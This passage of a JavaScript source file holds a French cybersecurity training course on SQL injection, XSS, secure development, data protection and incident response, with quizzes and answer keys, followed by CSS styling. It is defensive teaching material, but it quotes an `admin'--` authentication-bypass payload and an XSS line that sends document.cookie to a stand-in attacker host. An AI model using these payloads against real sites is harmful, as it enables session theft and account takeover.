              { heading: "Exploitation et impact réel", detail: "Via SQLi, un attaquant peut : extraire l'intégralité de la base de données (données clients, credentials), contourner l'authentification (`admin'--`), modifier/supprimer des données, dans certains cas exécuter des commandes système (via xp_cmdshell sur MS SQL Server). Outils d'exploitation automatisée : sqlmap, Havij. Des millions de records de données clients ont été volés via SQLi (LinkedIn 2012, Adobe 2013)." },
              { heading: "Prévention : requêtes préparées et ORM", detail: "La seule protection robuste : les requêtes préparées (Prepared Statements) / requêtes paramétrées — séparent le code SQL des données. Exemple PHP PDO : `$stmt = $pdo->prepare('SELECT * FROM users WHERE id = ?'); $stmt->execute([$id]);`. Les ORM (Hibernate, SQLAlchemy, ActiveRecord) utilisent des requêtes paramétrées par défaut. En complément : principe du moindre privilège sur les comptes SQL, WAF." },
            ],
            quiz: [
              { q: "La protection principale contre les injections SQL est :", opts: ["Le filtrage des caractères spéciaux", "Les requêtes préparées (Prepared Statements)", "Le chiffrement de la base de données", "La validation côté client uniquement"], a: 1 },
              { q: "L'injection `admin'--` dans un champ login permet de :", opts: ["Chiffrer le mot de passe", "Commenter la vérification du mot de passe et contourner l'authentification", "Créer un compte admin", "Supprimer la base de données"], a: 1 },
            ],
          },
        ],
      },
      {
        id: "s3-2", title: "Cross-Site Scripting (XSS)", badge: "🥇",
        description: "Comprendre les variantes XSS et implémenter les protections CSP.",
        cours: [
          {
            id: "c3-2-0", type: "text", title: "XSS : types, exploitation et Content Security Policy", duration: "7 min",
            content: [
              { heading: "Types de XSS : Reflected, Stored, DOM-based", detail: "Reflected XSS : le script malveillant est dans l'URL et renvoyé immédiatement dans la réponse — propagé via liens de phishing. Stored XSS (persistant) : le script est sauvegardé en base de données (commentaire, profil) et exécuté pour tous les visiteurs — le plus dangereux. DOM-based XSS : la vulnérabilité est dans le JavaScript côté client qui manipule le DOM avec des données non assainies (document.location, innerHTML)." },
              { heading: "Exploitation XSS : vol de session et plus", detail: "Exemples d'exploitation : vol de cookie de session (`document.location='https://attaquant.com/steal?c='+document.cookie`), keylogger JavaScript, redirection vers page de phishing, modification du contenu de la page (defacement), téléchargement drive-by. BeEF (Browser Exploitation Framework) : outil de démonstration des attaques XSS permettant de contrôler les navigateurs." },
              { heading: "Prévention : encodage et CSP", detail: "Encodage contextuel : encoder les sorties selon le contexte (HTML entity encoding pour le contenu HTML, JavaScript encoding pour le contexte JS). Bibliothèques : OWASP Java Encoder, DOMPurify (JavaScript sanitizer). Content Security Policy (CSP) : en-tête HTTP définissant les sources autorisées pour scripts, styles, images — bloque l'exécution de scripts inline non autorisés. HttpOnly sur les cookies : empêche l'accès JavaScript aux cookies de session." },
            ],
            quiz: [
              { q: "Le Stored XSS est plus dangereux que le Reflected XSS car :", opts: ["Il est plus difficile à détecter par les AV", "Le script est persistant et affecte tous les utilisateurs visitant la page", "Il ne nécessite pas de clic de l'utilisateur", "Il est exécuté côté serveur"], a: 1 },
              { q: "Content Security Policy (CSP) protège contre XSS en :", opts: ["Chiffrant le contenu de la page", "Définissant les sources autorisées pour les scripts et bloquant les scripts inline", "Filtrant les entrées utilisateur", "Validant les cookies"], a: 1 },
            ],
          },
        ],
      },
      {
        id: "s3-3", title: "Bonnes pratiques de développement sécurisé", badge: "⭐",
        description: "SDLC sécurisé, DevSecOps et intégration de la sécurité dans le cycle de développement.",
        cours: [
          {
            id: "c3-3-0", type: "text", title: "Secure SDLC et DevSecOps", duration: "7 min",
            content: [
              { heading: "Security by Design : intégrer la sécurité dès la conception", detail: "Threat Modeling (modélisation des menaces) : identifier les menaces dès la phase de conception. STRIDE (Spoofing, Tampering, Repudiation, Information Disclosure, DoS, Elevation of Privilege) — framework Microsoft. Secure coding standards : OWASP Secure Coding Practices, SEI CERT Coding Standards. Code review sécurisé : pair review avec checklist sécurité, formation des développeurs (OWASP WebGoat)." },
              { heading: "Outils SAST, DAST et SCA", detail: "SAST (Static Application Security Testing) : analyse le code source sans l'exécuter — SonarQube, Checkmarx, Semgrep. Détecte les vulnérabilités tôt dans le cycle. DAST (Dynamic Application Security Testing) : teste l'application en cours d'exécution — OWASP ZAP (open-source), Burp Suite Professional. SCA (Software Composition Analysis) : analyse les dépendances tierces — SNYK, Dependabot. Ces outils s'intègrent dans la CI/CD pipeline." },
              { heading: "WAF et protection en production", detail: "WAF (Web Application Firewall) : filtre le trafic HTTP/HTTPS malveillant avant qu'il atteigne l'application. Modes : blocage (produit) vs détection seule (audit). Règles : OWASP Core Rule Set (CRS), règles personnalisées. Solutions : ModSecurity (open-source), AWS WAF, Cloudflare WAF, Imperva. Limitation : le WAF est une défense complémentaire, pas un substitut au code sécurisé." },
            ],
            quiz: [
              { q: "SAST analyse :", opts: ["L'application en cours d'exécution", "Le code source statique sans l'exécuter", "Le trafic réseau", "Les logs applicatifs"], a: 1 },
              { q: "Le Threat Modeling est réalisé idéalement :", opts: ["Après la mise en production", "Lors des tests de sécurité", "Dès la phase de conception", "Lors du déploiement"], a: 2 },
            ],
          },
        ],
      },
    ],
  },

  /* ────────────────────────────────────────────────────────────────────────
     MODULE 5 — Protection des données en entreprise
  ──────────────────────────────────────────────────────────────────────── */
  {
    id: 4, emoji: "🗄️", title: "Protection des données en entreprise",
    sub: "Classification, chiffrement, DLP et conformité réglementaire",
    accent: "#34d399", accentDim: "rgba(52,211,153,0.08)", accentBorder: "rgba(52,211,153,0.20)",
    tag: "Data Prot.", xp: 100, color: "#34d399",
    sessions: [
      {
        id: "s4-0", title: "Classification des données", badge: "🥉",
        description: "Schémas de classification, étiquetage et gestion du cycle de vie des données.",
        cours: [
          {
            id: "c4-0-0", type: "text", title: "Schémas de classification et DLP", duration: "7 min",
            content: [
              { heading: "Niveaux de classification enterprise", detail: "Grille typique à 4 niveaux : Public (site web, communiqués de presse — aucune restriction), Interne (procédures, réunions internes — accès employés uniquement), Confidentiel (données RH, financières, contrats — accès sur besoin d'en connaître), Restreint/Secret (propriété intellectuelle, données réglementées, accès très limité et tracé). Chaque niveau détermine les contrôles applicables : chiffrement obligatoire, interdiction d'impression, non-partage externe." },
              { heading: "DLP — Data Loss Prevention", detail: "Les solutions DLP détectent et bloquent l'exfiltration de données sensibles. DLP endpoint : surveille les actions sur les postes (copie USB, impression, transfert). DLP réseau : inspecte le trafic sortant (email, web, FTP). DLP cloud : surveille les partages dans les services cloud (OneDrive, Google Drive, Dropbox). Solutions : Microsoft Purview DLP, Symantec DLP, Forcepoint. Défi : équilibre entre sécurité et productivité — trop de faux positifs découragent l'adoption." },
              { heading: "Étiquetage et Information Rights Management", detail: "Microsoft Information Protection (MIP) / Azure Information Protection : étiquetage des documents Office avec un niveau de classification. Les étiquettes déclenchent des actions automatiques : chiffrement, restriction d'impression, watermark, interdiction de transfert. IRM (Information Rights Management) : même après envoi, les droits sur le document peuvent être révoqués ou modifiés par l'émetteur." },
            ],
            quiz: [
              { q: "Le DLP endpoint protège contre :", opts: ["Les attaques réseau", "L'exfiltration de données via USB, impression ou transfert depuis les postes", "Les injections SQL", "Les malwares dans les emails"], a: 1 },
              { q: "L'IRM (Information Rights Management) permet de :", opts: ["Gérer les identités utilisateurs", "Contrôler les droits d'accès à un document même après son envoi", "Chiffrer le réseau", "Gérer les mots de passe"], a: 1 },
            ],
          },
        ],
      },
      {
        id: "s4-1", title: "Chiffrement des données", badge: "🥈",
        description: "Algorithmes, implémentation et gestion des clés en contexte professionnel.",
        cours: [
          {
            id: "c4-1-0", type: "text", title: "Chiffrement symétrique, asymétrique et hybride", duration: "7 min",
            content: [
              { heading: "Chiffrement symétrique : AES et cas d'usage", detail: "AES (Advanced Encryption Standard) : standard mondial pour le chiffrement symétrique. AES-128 : 128 bits de clé (suffisant pour la plupart des usages), AES-256 : 256 bits (données très sensibles, recommandé NSA Suite B). Modes d'opération importants : AES-GCM (Galois/Counter Mode) offre confidentialité ET intégrité — recommandé. Chiffrement disque : BitLocker (Windows AES-256), FileVault 2 (macOS), LUKS (Linux)." },
              { heading: "Chiffrement asymétrique : RSA, ECC et PKI", detail: "RSA : algorithme asymétrique reposant sur la difficulté de factoriser de grands nombres. RSA-2048 bits minimum, RSA-4096 pour les usages à long terme. ECC (Elliptic Curve Cryptography) : sécurité équivalente à RSA avec des clés beaucoup plus courtes (ECDSA-256 ≈ RSA-3072) — privilégié pour les certificats TLS et les environnements contraints. PKI (Public Key Infrastructure) : infrastructure de gestion des certificats X.509." },
              { heading: "Gestion des clés (KMS) et HSM", detail: "La sécurité du chiffrement dépend intégralement de la sécurité des clés. KMS (Key Management Service) : AWS KMS, Azure Key Vault, Google Cloud KMS — gestion centralisée, rotation automatique, audit. HSM (Hardware Security Module) : module matériel dédié au stockage et aux opérations cryptographiques — immuable, certifié FIPS 140-2. Principe : les clés de chiffrement ne doivent jamais être stockées à côté des données chiffrées." },
            ],
            quiz: [
              { q: "AES-GCM est recommandé car il offre :", opts: ["Uniquement la confidentialité", "Confidentialité ET intégrité des données", "Uniquement l'authentification", "La compression des données"], a: 1 },
              { q: "Un HSM est utilisé pour :", opts: ["Héberger des sites web sécurisés", "Stocker et protéger les clés cryptographiques en matériel", "Chiffrer les emails", "Gérer les identités utilisateurs"], a: 1 },
            ],
          },
        ],
      },
      {
        id: "s4-2", title: "Gestion sécurisée des fichiers sensibles", badge: "🥇",
        description: "Solutions de partage sécurisé et bonnes pratiques de gestion documentaire.",
        cours: [
          {
            id: "c4-2-0", type: "text", title: "Partage et stockage sécurisé des fichiers", duration: "5 min",
            content: [
              { heading: "Risques du partage non maîtrisé", detail: "Usages à risque fréquents en entreprise : envoi de fichiers sensibles via WeTransfer/Dropbox personnel (sortie du périmètre de contrôle), partage de liens sans date d'expiration, envoi de fichiers non chiffrés par email, utilisation de messageries grand public (WhatsApp) pour des documents confidentiels. Chaque canal non maîtrisé est un vecteur de fuite de données (shadow IT)." },
              { heading: "Solutions de partage sécurisé enterprise", detail: "SharePoint/OneDrive for Business : contrôle des droits granulaire, audit des accès, MFA, intégration DLP. Tresorit/Egnyte : chiffrement E2E, contrôle total par l'entreprise, souveraineté des données. Pour les transferts volumineux sécurisés : SFTP, AS2 (Electronic Data Interchange). Archivage légal et eDiscovery : Microsoft Exchange Online Archiving, journalisation réglementaire (RGPD, SOX, HIPAA)." },
              { heading: "Politique de rétention et destruction sécurisée", detail: "Politique de rétention : définir les durées de conservation par type de données (RGPD art. 5 : limitation de la conservation). Destruction sécurisée des supports : écrasement de données (DoD 5220.22-M, NIST SP 800-88), démagnétisation, destruction physique certifiée pour les disques contenant des données très sensibles. Certificat de destruction à conserver pour la conformité." },
            ],
            quiz: [
              { q: "Le Shadow IT en matière de partage de fichiers désigne :", opts: ["Les fichiers système cachés", "L'utilisation non autorisée d'outils personnels pour partager des données pro", "Les sauvegardes automatiques", "Les fichiers chiffrés non indexés"], a: 1 },
              { q: "SFTP se distingue de FTP par :", opts: ["Sa rapidité de transfert", "Son chiffrement SSH des données en transit", "Sa compatibilité navigateur", "Sa gestion des droits RBAC"], a: 1 },
            ],
          },
        ],
      },
      {
        id: "s4-3", title: "Réglementations : RGPD et conformité", badge: "⭐",
        description: "Comprendre et appliquer les exigences réglementaires en matière de protection des données.",
        cours: [
          {
            id: "c4-3-0", type: "text", title: "RGPD, NIS2 et cadres de conformité", duration: "7 min",
            content: [
              { heading: "RGPD : obligations opérationnelles clés", detail: "Privacy by Design & by Default : intégrer la protection des données dès la conception. Registre des traitements (art. 30) : inventaire de tous les traitements de données personnelles. DPIA (Data Protection Impact Assessment) : analyse d'impact pour les traitements à risque élevé. DPO (Délégué à la Protection des Données) : obligatoire pour certaines organisations. Notification de violation : 72h à la CNIL, communication aux personnes concernées si risque élevé." },
              { heading: "NIS2 : directive européenne de cybersécurité", detail: "La directive NIS2 (transposée en droit français) étend NIS1 à de nombreux nouveaux secteurs (administrations, industrie, services numériques). Obligations : mesures de sécurité adaptées aux risques, notification d'incidents significatifs dans les 24h (rapport préliminaire) et 72h (rapport complet), supply chain security, formation de la direction. Sanctions : jusqu'à 10 M€ ou 2% du CA mondial." },
              { heading: "ISO 27001, SOC 2 et cadres de conformité", detail: "ISO 27001 : norme internationale pour les Systèmes de Management de la Sécurité de l'Information (SMSI). Certifiante — audit par tierce partie. Processus : analyse des risques → traitement → PDCA (Plan-Do-Check-Act). SOC 2 Type II : audit de sécurité basé sur les critères AICPA (Trust Services Criteria) — exigé par de nombreux clients B2B américains. DORA (Digital Operational Resilience Act) : résilience opérationnelle pour le secteur financier EU." },
            ],
            quiz: [
              { q: "Le RGPD impose la notification à la CNIL d'une violation de données dans :", opts: ["24h", "48h", "72h", "7 jours"], a: 2 },
              { q: "NIS2 impose aux entités concernées de notifier un incident significatif dans :", opts: ["24h pour le rapport préliminaire", "48h", "72h", "1 semaine"], a: 0 },
            ],
          },
        ],
      },
    ],
  },

  /* ────────────────────────────────────────────────────────────────────────
     MODULE 6 — Gestion des incidents de sécurité
  ──────────────────────────────────────────────────────────────────────── */
  {
    id: 5, emoji: "🚨", title: "Gestion des incidents de sécurité",
    sub: "Détection, réponse, forensique et amélioration continue post-incident",
    accent: "#fbbf24", accentDim: "rgba(251,191,36,0.08)", accentBorder: "rgba(251,191,36,0.20)",
    tag: "IR", xp: 110, color: "#fbbf24",
    sessions: [
      {
        id: "s5-0", title: "Qu'est-ce qu'un incident de sécurité ?", badge: "🥉",
        description: "Définition, classification des incidents et modèle de maturité SOC.",
        cours: [
          {
            id: "c5-0-0", type: "text", title: "Définition et classification des incidents", duration: "6 min",
            content: [
              { heading: "Incident vs événement de sécurité", detail: "Événement de sécurité (security event) : toute action observable sur un SI (connexion, accès à un fichier, requête réseau). Alerte de sécurité : événement correspondant à une règle de détection — peut être un faux positif. Incident de sécurité : événement confirmé ayant un impact négatif sur la confidentialité, intégrité ou disponibilité des données/systèmes. Tous les incidents sont des événements, mais tous les événements ne sont pas des incidents." },
              { heading: "Classification et niveaux de sévérité", detail: "Sévérité P1 (Critique) : compromission active d'un système critique, ransomware, exfiltration de données confirmée — réponse immédiate 24/7. P2 (Majeur) : accès non autorisé, malware détecté non contenu — réponse dans les 4h. P3 (Modéré) : tentatives d'intrusion détectées, violation de politique — réponse dans les 24h. P4 (Mineur) : avertissements AV, incidents sans impact — traitement dans le cycle normal." },
              { heading: "Types d'incidents fréquents en entreprise", detail: "Compromission de credentials : phishing réussi, stuffing, brute force. Infection malware : ransomware, RAT, cryptominer. Accès non autorisé : compromission de compte, insider threat. Fuite de données : DLP alert, email externe avec PJ sensible. DoS/DDoS : indisponibilité de services. Chaque type nécessite un playbook de réponse spécifique — un SOC mature dispose de 20-50 playbooks documentés." },
            ],
            quiz: [
              { q: "Un incident de sécurité est :", opts: ["Tout événement dans les logs", "Un événement confirmé ayant un impact négatif sur la CIA des données", "Une alerte antivirus non confirmée", "Un test de sécurité planifié"], a: 1 },
              { q: "Un incident P1 (Critique) requiert une réponse :", opts: ["Dans les 7 jours", "Dans les 24h", "Immédiate, 24/7", "Dans les 4h"], a: 2 },
            ],
          },
        ],
      },
      {
        id: "s5-1", title: "Détecter une activité suspecte", badge: "🥈",
        description: "SIEM, outils de détection et indicateurs de compromission (IoC).",
        cours: [
          {
            id: "c5-1-0", type: "text", title: "SIEM, EDR et détection des menaces", duration: "7 min",
            content: [
              { heading: "SIEM — Security Information and Event Management", detail: "Le SIEM collecte, normalise et corrèle les logs de toutes les sources (réseau, endpoint, cloud, applications) pour détecter des patterns d'attaque impossibles à voir source par source. Fonctions : agrégation de logs, corrélation d'événements, alerting, investigation forensique. Solutions : Splunk, Microsoft Sentinel, IBM QRadar, Elastic SIEM. Défi : SIEM génère de nombreuses alertes — le SOC doit prioriser et réduire les faux positifs (SOARization)." },
              { heading: "IoC et IoA : Indicators of Compromise vs Attack", detail: "IoC (Indicators of Compromise) : preuves qu'une compromission a eu lieu. Exemples : hash MD5/SHA256 d'un malware connu, adresse IP C2 malveillante, domaine malveillant, clé de registre suspecte. IoA (Indicators of Attack) : signaux d'une attaque en cours avant compromission. Exemples : reconnaissance réseau inhabituelle, tentatives de mouvement latéral, exfiltration DNS. MITRE ATT&CK : framework taxonomisant les techniques et tactiques des attaquants — référence mondiale pour la détection." },
              { heading: "Threat Hunting proactif", detail: "Contrairement à la détection réactive (alertes SIEM), le threat hunting est une recherche proactive de menaces qui ont contourné les défenses automatisées. Hypothèse → investigation → conclusion. Exemple de chasse : 'rechercher les processus PowerShell faisant des requêtes DNS inhabituelles' — signal d'un C2 ou d'une exfiltration DNS. Prerequis : bons logs (EDR, DNS, proxy), hypothèses basées sur le threat intelligence, compétences analyste." },
            ],
            quiz: [
              { q: "Un IoC (Indicator of Compromise) est :", opts: ["Une tentative d'attaque en cours", "Une preuve qu'une compromission a déjà eu lieu", "Un outil de détection", "Une règle de pare-feu"], a: 1 },
              { q: "Le MITRE ATT&CK est :", opts: ["Un outil SIEM", "Un antivirus", "Un framework taxonomisant les techniques et tactiques des attaquants", "Un protocole réseau sécurisé"], a: 2 },
            ],
          },
        ],
      },
      {
        id: "s5-2", title: "Procédure de réponse aux incidents", badge: "🥇",
        description: "Cycle NIST SP 800-61, containment, éradication et recovery.",
        cours: [
          {
            id: "c5-2-0", type: "text", title: "Cycle de réponse aux incidents NIST SP 800-61", duration: "7 min",
            content: [
              { heading: "Phase 1 — Préparation", detail: "Avant l'incident : établir l'IRT (Incident Response Team), documenter les playbooks pour chaque type d'incident, former l'équipe, tester les procédures via des exercices (tabletop exercises, simulations). Préparer les outils : forensic workstation, jump bag, contacts des prestataires forensic, assureur cyber. Sans préparation, le temps de réponse est multiplié par 3-5x lors d'un incident réel." },
              { heading: "Phase 2 — Détection & Analyse, Phase 3 — Containment", detail: "Détection & Analyse : confirmer l'incident, déterminer le scope (systèmes affectés, données exposées), documenter les preuves (hash des logs, captures réseau, dumps mémoire). Containment : isoler les systèmes compromis (déconnexion réseau, non extinction — préserve les preuves en mémoire vive), bloquer les indicateurs réseau (IP C2, domaines), révoquer les credentials compromis, activer les back-ups hors ligne." },
              { heading: "Phase 4 — Éradication, Phase 5 — Recovery, Phase 6 — Lessons Learned", detail: "Éradication : supprimer le malware, fermer les vecteurs d'entrée (patcher la vulnérabilité exploitée), corriger les configurations compromises. Recovery : restauration depuis des sauvegardes saines vérifiées (hash), tests de fonctionnement, monitoring renforcé post-incident (surveillance 30 jours). Lessons Learned : post-mortem dans les 2 semaines, timeline de l'incident, causes racines (root cause analysis), plan d'amélioration." },
            ],
            quiz: [
              { q: "Lors du containment, pourquoi ne pas éteindre immédiatement un système compromis ?", opts: ["Pour continuer à observer l'attaquant", "Pour préserver les preuves en mémoire vive (RAM)", "Pour éviter la perte de données", "Pour maintenir la disponibilité"], a: 1 },
              { q: "La phase 'Lessons Learned' doit être réalisée :", opts: ["Pendant l'incident", "Avant l'incident", "Dans les 2 semaines après la résolution", "6 mois après l'incident"], a: 2 },
            ],
          },
        ],
      },
      {
        id: "s5-3", title: "Rapport et analyse post-incident", badge: "⭐",
        description: "Documentation des incidents, métriques SOC et communication de crise.",
        cours: [
          {
            id: "c5-3-0", type: "text", title: "Documentation post-incident et métriques", duration: "6 min",
            content: [
              { heading: "Structure d'un rapport d'incident", detail: "Un rapport d'incident complet contient : résumé exécutif (1 page pour la direction), chronologie détaillée de l'incident (timeline), systèmes et données affectés, vecteur d'attaque initial (patient zéro), TTPs de l'attaquant (MITRE ATT&CK), indicateurs de compromission (IoC à partager), actions de réponse prises, recommandations de remédiation, plan d'action avec responsables et deadlines." },
              { heading: "Métriques SOC clés", detail: "MTTD (Mean Time To Detect) : temps moyen entre la compromission et sa détection — industrie : 207 jours selon IBM CODB 2024. MTTR (Mean Time To Respond/Remediate) : temps moyen de résolution post-détection — objectif <4h pour incidents critiques. Taux de faux positifs : ratio faux positifs/total alertes — objectif <20%. Taux de couverture MITRE ATT&CK : pourcentage de techniques couvertes par les règles de détection." },
              { heading: "Communication de crise et notification réglementaire", detail: "Communication interne : notification de la direction dans les 2h pour un P1, activation du plan de continuité si nécessaire. Communication externe : CNIL dans les 72h si données personnelles impactées (RGPD art. 33), ANSSI pour les OIV/OSE, autorités judiciaires si nécessaire. Communication clients : ne pas communiquer prématurément, coordonner avec le service juridique et communication. Dark web monitoring : surveiller si des données volées sont publiées/vendues." },
            ],
            quiz: [
              { q: "Le MTTD (Mean Time To Detect) mesure :", opts: ["Le temps de réparation d'un incident", "Le temps entre la compromission et sa détection", "Le nombre d'alertes par jour", "La durée d'une session d'attaque"], a: 1 },
              { q: "En cas de violation de données personnelles, la CNIL doit être notifiée dans :", opts: ["24h", "48h", "72h", "7 jours"], a: 2 },
            ],
          },
        ],
      },
    ],
  },
];
const TOTAL_SESSIONS = PARCOURS.reduce((s, p) => s + p.sessions.length, 0);
const TOTAL_COURS = PARCOURS.reduce((s, p) => p.sessions.reduce((ss, sess) => ss + sess.cours.length, 0) + s, 0);
const TOTAL_XP = PARCOURS.reduce((s, p) => s + p.xp, 0);

/* ══════════════════════════════════════════════════════════════════════════════
   STYLES — Thème dark professionnel
══════════════════════════════════════════════════════════════════════════════ */
const S = `
@import url('https://fonts.googleapis.com/css2?family=Plus+Jakarta+Sans:wght@300;400;500;600;700&family=Instrument+Serif:ital@0;1&family=JetBrains+Mono:wght@400;500&display=swap');

:root {
  --bg: #060810;
  --surface: #0c0f1a;
  --surface2: #111520;
  --surface3: #161b28;
  --border: rgba(255,255,255,0.055);
  --border2: rgba(255,255,255,0.10);
  --border3: rgba(255,255,255,0.16);
  --text: #e8edf5;
  --text2: #9ba3b4;
  --text3: #5a6377;
  --accent: #22d3ee;
  --accent2: #a78bfa;
  --green: #34d399;
  --amber: #fbbf24;
  --red: #f87171;
  --r: 12px; --r-sm: 8px; --r-lg: 18px;
}

*,*::before,*::after { box-sizing: border-box; margin: 0; padding: 0; }
html { font-size: 16px; -webkit-font-smoothing: antialiased; }
body { font-family: 'Plus Jakarta Sans', sans-serif; background: var(--bg); color: var(--text); line-height: 1.5; }
button { cursor: pointer; border: none; outline: none; font-family: inherit; }
input, select { font-family: inherit; }
::-webkit-scrollbar { width: 3px; }
::-webkit-scrollbar-thumb { background: rgba(255,255,255,0.08); border-radius: 2px; }
.serif { font-family: 'Instrument Serif', serif; }
.mono { font-family: 'JetBrains Mono', monospace; }

/* ── Layout ── */
.app { display: flex; height: 100vh; overflow: hidden; }
.sidebar { width: 248px; min-width: 248px; background: var(--surface); border-right: 1px solid var(--border); display: flex; flex-direction: column; overflow: hidden; }
.content-area { flex: 1; display: flex; flex-direction: column; overflow: hidden; }
.topbar { height: 56px; min-height: 56px; padding: 0 28px; display: flex; align-items: center; justify-content: space-between; border-bottom: 1px solid var(--border); background: var(--bg); }
.page { flex: 1; overflow-y: auto; padding: 28px 32px; }

/* ── Sidebar ── */
.logo-mark { width: 32px; height: 32px; border-radius: 9px; background: linear-gradient(135deg,#22d3ee,#a78bfa); display: flex; align-items: center; justify-content: center; flex-shrink: 0; }
.nav-section-label { font-size: 10px; font-weight: 600; letter-spacing: .08em; text-transform: uppercase; color: var(--text3); padding: 0 14px; margin: 18px 0 5px; }
.nav-link { display: flex; align-items: center; gap: 9px; padding: 8px 14px; border-radius: var(--r-sm); font-size: 13px; font-weight: 500; color: var(--text2); cursor: pointer; transition: all .14s; margin: 1px 8px; white-space: nowrap; overflow: hidden; }
.nav-link:hover { background: var(--surface3); color: var(--text); }
.nav-link.active { background: rgba(34,211,238,0.09); color: var(--accent); font-weight: 600; }
.nav-sub { display: flex; align-items: center; gap: 8px; padding: 6px 12px 6px 28px; border-radius: var(--r-sm); font-size: 12px; font-weight: 400; color: var(--text3); cursor: pointer; transition: all .13s; margin: 1px 8px; }
.nav-sub:hover { color: var(--text2); background: var(--surface2); }
.nav-sub.active { color: var(--text); font-weight: 600; }

/* ── Buttons ── */
.btn { display: inline-flex; align-items: center; justify-content: center; gap: 7px; padding: 9px 18px; border-radius: var(--r-sm); font-size: 13px; font-weight: 600; transition: all .15s; white-space: nowrap; }
.btn-xs { padding: 5px 12px; font-size: 12px; border-radius: 6px; gap: 5px; }
.btn-sm { padding: 7px 14px; font-size: 12px; gap: 6px; }
.btn-lg { padding: 12px 24px; font-size: 14px; gap: 8px; }
.btn-primary { background: var(--accent); color: #060810; font-weight: 700; }
.btn-primary:hover { background: #38e0f8; box-shadow: 0 4px 16px rgba(34,211,238,.25); }
.btn-primary:disabled { opacity: .3; cursor: not-allowed; }
.btn-ghost { background: transparent; color: var(--text2); border: 1px solid var(--border2); }
.btn-ghost:hover { background: var(--surface3); color: var(--text); border-color: var(--border3); }
.btn-subtle { background: rgba(255,255,255,.05); color: var(--text2); }
.btn-subtle:hover { background: rgba(255,255,255,.09); color: var(--text); }

/* ── Cards ── */
.card { background: var(--surface); border: 1px solid var(--border); border-radius: var(--r); }
.card-inset { background: rgba(255,255,255,0.018); border: 1px solid var(--border); border-radius: var(--r-sm); }
.hoverable { transition: border-color .18s, box-shadow .18s, transform .18s; }
.hoverable:hover { border-color: var(--border2); box-shadow: 0 8px 32px rgba(0,0,0,.4); transform: translateY(-1px); }

/* ── Badge ── */
.badge { display: inline-flex; align-items: center; padding: 2px 8px; border-radius: 99px; font-size: 10px; font-weight: 600; letter-spacing: .03em; }
.badge-outline { border: 1px solid; background: transparent; }

/* ── Progress ── */
.prog { height: 3px; background: rgba(255,255,255,.06); border-radius: 99px; overflow: hidden; }
.prog-fill { height: 100%; border-radius: 99px; background: linear-gradient(90deg,var(--accent),var(--accent2)); transition: width .9s cubic-bezier(.4,0,.2,1); }
.prog-sm { height: 2px; }

/* ── KPI ── */
.kpi-label { font-size: 11px; font-weight: 500; color: var(--text3); text-transform: uppercase; letter-spacing: .07em; margin-bottom: 10px; }
.kpi-value { font-size: 28px; font-weight: 300; color: var(--text); line-height: 1; margin-bottom: 4px; }
.kpi-sub { font-size: 12px; color: var(--text3); }

/* ── Cours tabs ── */
.ctab { display: flex; align-items: center; gap: 9px; padding: 9px 12px; border-radius: var(--r-sm); font-size: 12.5px; font-weight: 500; cursor: pointer; transition: all .15s; border: 1px solid transparent; text-align: left; width: 100%; background: transparent; color: var(--text2); }
.ctab:hover { background: var(--surface3); color: var(--text); }
.ctab.ct-on { background: rgba(34,211,238,0.07); border-color: rgba(34,211,238,0.18); color: var(--accent); }
.ctab.ct-done { color: var(--green); }

/* ── Quiz ── */
.qopt { width: 100%; padding: 13px 16px; background: rgba(255,255,255,.025); border: 1px solid var(--border); border-radius: var(--r-sm); color: var(--text2); font-family: inherit; font-size: 14px; font-weight: 400; text-align: left; display: flex; align-items: center; gap: 12px; transition: all .16s; line-height: 1.45; }
.qopt:hover:not(:disabled) { background: rgba(34,211,238,.06); border-color: rgba(34,211,238,.2); color: var(--text); transform: translateX(2px); }
.qopt:disabled { cursor: not-allowed; }
.qopt.q-correct { background: rgba(52,211,153,.08)!important; border-color: rgba(52,211,153,.35)!important; color: #34d399!important; }
.qopt.q-wrong { background: rgba(248,113,113,.07)!important; border-color: rgba(248,113,113,.3)!important; color: #f87171!important; }

/* ── Video ── */
.vid-wrap { position: relative; padding-bottom: 56.25%; height: 0; overflow: hidden; border-radius: var(--r); background: #0a0d17; }
.vid-wrap iframe { position: absolute; top: 0; left: 0; width: 100%; height: 100%; border: 0; }

/* ── Input ── */
.inp { width: 100%; padding: 10px 14px; background: var(--surface2); border: 1px solid var(--border2); border-radius: var(--r-sm); color: var(--text); font-size: 13.5px; font-family: inherit; font-weight: 400; transition: border-color .15s; outline: none; }
.inp:focus { border-color: var(--accent); background: var(--surface3); box-shadow: 0 0 0 3px rgba(34,211,238,0.08); }
.inp::placeholder { color: var(--text3); }
.inp-label { font-size: 10.5px; font-weight: 600; color: var(--text3); text-transform: uppercase; letter-spacing: .07em; margin-bottom: 5px; display: block; }

/* ── Modal ── */
.modal-bg { position: fixed; inset: 0; background: rgba(6,8,16,0.75); backdrop-filter: blur(6px); display: flex; align-items: center; justify-content: center; z-index: 9999; }

/* ── Drop panel ── */
.drop-panel { position: absolute; top: calc(100% + 8px); background: var(--surface); border: 1px solid var(--border2); border-radius: var(--r); box-shadow: 0 16px 48px rgba(0,0,0,.5); z-index: 9999; overflow: hidden; animation: slideDown .18s ease; }

/* ── Separator ── */
.sep { height: 1px; background: var(--border); }

/* ── Content point ── */
.cp { display: flex; flex-direction: column; gap: 6px; padding: 14px 16px; background: rgba(255,255,255,.018); border: 1px solid var(--border); border-radius: var(--r-sm); transition: border-color .2s; }
.cp:hover { border-color: var(--border2); }
.cp-num { width: 22px; height: 22px; border-radius: 5px; flex-shrink: 0; display: flex; align-items: center; justify-content: center; font-family: 'JetBrains Mono',monospace; font-size: 10px; font-weight: 500; }

/* ── Session card ── */
.sess-card { background: var(--surface); border: 1px solid var(--border); border-radius: var(--r); overflow: hidden; transition: all .2s; cursor: pointer; }
.sess-card:hover:not(.locked) { border-color: var(--border2); transform: translateY(-2px); box-shadow: 0 12px 40px rgba(0,0,0,.4); }
.sess-card.locked { opacity: .35; cursor: not-allowed; pointer-events: none; }

/* ── Module card ── */
.module-card { padding: 20px; border-radius: var(--r); background: var(--surface); border: 1px solid var(--border); cursor: pointer; transition: all .2s; position: relative; overflow: hidden; }
.module-card:hover { border-color: var(--border2); transform: translateY(-2px); box-shadow: 0 12px 40px rgba(0,0,0,.4); }
.module-card .card-glow { position: absolute; top: -60px; right: -60px; width: 180px; height: 180px; border-radius: 50%; pointer-events: none; opacity: .35; filter: blur(50px); }

/* ── Animations ── */
@keyframes fadeUp { from { opacity: 0; transform: translateY(12px); } to { opacity: 1; transform: translateY(0); } }
@keyframes scaleIn { from { opacity: 0; transform: scale(.96); } to { opacity: 1; transform: scale(1); } }
